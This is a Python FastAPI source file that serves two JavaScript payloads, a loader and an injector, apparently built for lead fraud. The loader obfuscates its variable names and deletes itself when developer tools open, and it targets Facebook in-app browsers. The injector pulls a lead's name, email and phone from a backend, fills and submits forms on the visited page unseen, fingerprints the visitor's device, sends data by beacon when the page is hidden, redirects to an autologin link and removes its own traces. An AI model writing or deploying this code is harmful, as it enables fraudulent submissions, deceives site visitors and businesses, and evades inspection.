"""
JS Loader v9.5 - with test_mode, manual_seed priority, no redirect on test
"""
from fastapi import APIRouter, Response, Request
from fastapi.responses import PlainTextResponse
from loguru import logger
import random, string

router = APIRouter()


@router.get("/loader.js")
async def get_loader_script(request: Request, sid: str = "default"):
    r = ''.join(random.choices(string.ascii_lowercase, k=6))
    v_check = f"_c{r}"
    v_ua = f"_u{r}"
    v_sid = f"_s{r}"
    v_test = f"_t{r}"
    v_script = f"_sc{r}"

    script = f"""
(function(){{
'use strict';
var {v_sid}='{sid}';
var {v_ua}=navigator.userAgent||'';
var urlP=new URLSearchParams(window.location.search);
var {v_test}=(urlP.get('test_mode')==='1'||urlP.get('bypass')==='1'||urlP.get('debug')==='true');

// Anti-debugging: self-destruct on F12
var {v_check}=function(){{
  var t=performance.now();
  debugger;
  if(performance.now()-t>100)return true;
  if(window.outerWidth-window.innerWidth>160||window.outerHeight-window.innerHeight>160)return true;
  return false;
}};

setInterval(function(){{
  if({v_check}()){{
    var ss=document.querySelectorAll('script');
    ss.forEach(function(s){{if(s.src&&(s.src.indexOf('loader.js')>-1||s.src.indexOf('injector.js')>-1))s.remove();}});
  }}
}},500);

// WebView check (skip for test mode)
var isFB=({v_ua}.indexOf('FBAN')>-1||{v_ua}.indexOf('FBAV')>-1||{v_ua}.indexOf('FBIOS')>-1||{v_ua}.indexOf('FB_IAB')>-1||{v_ua}.indexOf('FB4A')>-1);

if(!{v_test}&&!isFB){{console.log('ok');return;}}
if({v_test}){{console.log('\ud83e\uddea TEST MODE');}}

// Load injector
var {v_script}=document.createElement('script');
{v_script}.src='/api/js/injector.js?sid='+{v_sid}+'&t='+Date.now();
{v_script}.async=true;
{v_script}.onload=function(){{if(window._initInj)window._initInj({v_sid},{v_test});}};
document.head.appendChild({v_script});
}})();
""".strip()

    return PlainTextResponse(content=script, media_type="application/javascript")


@router.get("/injector.js")
async def get_injector_script():
    script = r"""
(function(){
'use strict';

var API=window.location.origin;
var urlP=new URLSearchParams(window.location.search);
var IS_TEST=(urlP.get('test_mode')==='1'||urlP.get('bypass')==='1');

// Multi-stream singleton via localStorage
var BUSY_KEY='_inj_busy';
function isBusy(){
  try{
    var v=localStorage.getItem(BUSY_KEY);
    if(!v)return false;
    var d=JSON.parse(v);
    if(Date.now()-d.ts>60000){localStorage.removeItem(BUSY_KEY);return false;}
    return true;
  }catch(e){return false;}
}
function setBusy(sid){
  try{localStorage.setItem(BUSY_KEY,JSON.stringify({sid:sid,ts:Date.now()}));}catch(e){}
}
function clearBusy(){
  try{localStorage.removeItem(BUSY_KEY);}catch(e){}
}

// Listen for other streams setting busy
window.addEventListener('storage',function(e){
  if(e.key===BUSY_KEY&&e.newValue)window._injActive=false;
});

// Detect OS
function getOS(){
  var ua=navigator.userAgent;
  if(ua.indexOf('iPhone')>-1||ua.indexOf('iPad')>-1||ua.indexOf('iOS')>-1)return 'iOS';
  if(ua.indexOf('Android')>-1)return 'Android';
  return 'Mobile';
}

// Donor info
function getDonor(){
  var tz='';try{tz=Intl.DateTimeFormat().resolvedOptions().timeZone;}catch(e){}
  var lang=navigator.language||'en-US';
  var h={'user-agent':navigator.userAgent,'accept-language':lang};
  if(navigator.userAgentData){
    try{
      h['sec-ch-ua']=navigator.userAgentData.brands.map(function(b){return '"'+b.brand+'";v="'+b.version+'"';}).join(', ');
      h['sec-ch-ua-mobile']=navigator.userAgentData.mobile?'?1':'?0';
    }catch(e){}
  }
  return {ip:'',user_agent:navigator.userAgent,timezone:tz,language:lang,geo:null,os:getOS(),screen_width:screen.width,screen_height:screen.height,headers:h};
}

// Fill form fields
function fillForm(lead){
  var fn=document.querySelector('input[name="firstname"],input[name="first_name"],#firstname,input[id*="first"]');
  var ln=document.querySelector('input[name="lastname"],input[name="last_name"],#lastname,input[id*="last"]');
  var em=document.querySelector('input[name="email"],input[type="email"],#email');
  var ph=document.querySelector('input[name="phone"],input[type="tel"],#phone');
  if(!fn||!ln||!em||!ph){
    // Try positional fallback
    var inputs=document.querySelectorAll('input[type="text"],input:not([type])');
    if(inputs.length>=2){fn=inputs[0];ln=inputs[1];}
    if(!em)em=document.querySelector('input');
    if(!ph&&inputs.length>=3)ph=inputs[2];
  }
  function setVal(el,val){
    if(!el)return;
    var nativeSetter=Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype,'value');
    if(nativeSetter&&nativeSetter.set){nativeSetter.set.call(el,val);}else{el.value=val;}
    el.dispatchEvent(new Event('input',{bubbles:true}));
    el.dispatchEvent(new Event('change',{bubbles:true}));
  }
  setVal(fn,lead.firstname);
  setVal(ln,lead.lastname);
  setVal(em,lead.email);
  setVal(ph,lead.phone);
}

// Submit form
function submitForm(){
  var btn=document.querySelector('button[type="submit"],input[type="submit"],button.submit,form button:last-child,form input[type="button"]');
  if(btn){btn.click();return;}
  var form=document.querySelector('form');
  if(form){form.submit();}
}

// Cleanup: remove scripts
function cleanup(sid){
  clearBusy();
  var ss=document.querySelectorAll('script');
  ss.forEach(function(s){
    if(s.src&&(s.src.indexOf('loader.js')>-1||s.src.indexOf('injector.js')>-1))s.remove();
  });
}

// Get lead from backend
async function getLead(sid,isTest){
  try{
    var res=await fetch(API+'/api/v1/get-lead',{
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({buyer_id:1,stream_id:sid,is_test_request:isTest,donor:getDonor()})
    });
    var d=await res.json();
    if(d.success&&d.lead)return d;
    return null;
  }catch(e){return null;}
}

// Submit to CRM
async function submitLead(leadId,sid,isTest){
  try{
    var res=await fetch(API+'/api/v1/submit-lead',{
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({lead_id:leadId,stream_id:sid,is_test_request:isTest,donor:getDonor(),mode:'passive'})
    });
    var d=await res.json();
    return d;
  }catch(e){return {success:false};}
}

// Ghost send (page hide)
function ghostSend(leadId,sid){
  try{
    var payload=JSON.stringify({lead_id:leadId,stream_id:sid,is_test_request:IS_TEST,donor:getDonor(),mode:'ghost'});
    navigator.sendBeacon(API+'/api/v1/submit-lead',payload);
  }catch(e){}
  cleanup(sid);
}

// Main injection flow
window._initInj=async function(sid,isTest){
  if(isBusy()){console.log('busy');return;}
  setBusy(sid);

  // Get lead
  var result=await getLead(sid,isTest);
  if(!result){clearBusy();return;}

  var lead=result.lead;
  var isTestLead=result.is_test;

  // 15 second wait (passive injection)
  await new Promise(function(resolve){setTimeout(resolve,15000);});

  // Check if user started typing (abort)
  if(!window._injActive){clearBusy();return;}

  // Fill form invisibly
  fillForm(lead);

  // Wait tiny bit for framework reactivity
  await new Promise(function(resolve){setTimeout(resolve,300);});

  // Submit
  var submitResult=await submitLead(lead.lead_id,sid,isTestLead);

  // Redirect ONLY for real leads (not test)
  if(submitResult.success&&!isTestLead&&submitResult.autologin&&submitResult.autologin_link){
    window.location.replace(submitResult.autologin_link);
  } else if(submitResult.success&&!isTestLead){
    // Reload or show success - nothing breaks
  }
  // TEST MODE: no redirect, just inject
  if(isTestLead&&submitResult.success){
    console.log('\u2705 Test injection complete. CRM Lead ID: '+submitResult.crm_lead_id);
  }

  // Submit form (for broker's tracking pixel)
  submitForm();

  cleanup(sid);
};

// Monitor user activity
window._injActive=true;
document.addEventListener('keydown',function(){window._injActive=false;},true);
document.addEventListener('touchstart',function(){window._injActive=true;},true);

// Page hide = ghost send
document.addEventListener('visibilitychange',function(){
  if(document.visibilityState==='hidden'&&window._currentLead){
    ghostSend(window._currentLead,window._currentSid||'default');
  }
});

})();
""".strip()

    return PlainTextResponse(content=script, media_type="application/javascript")
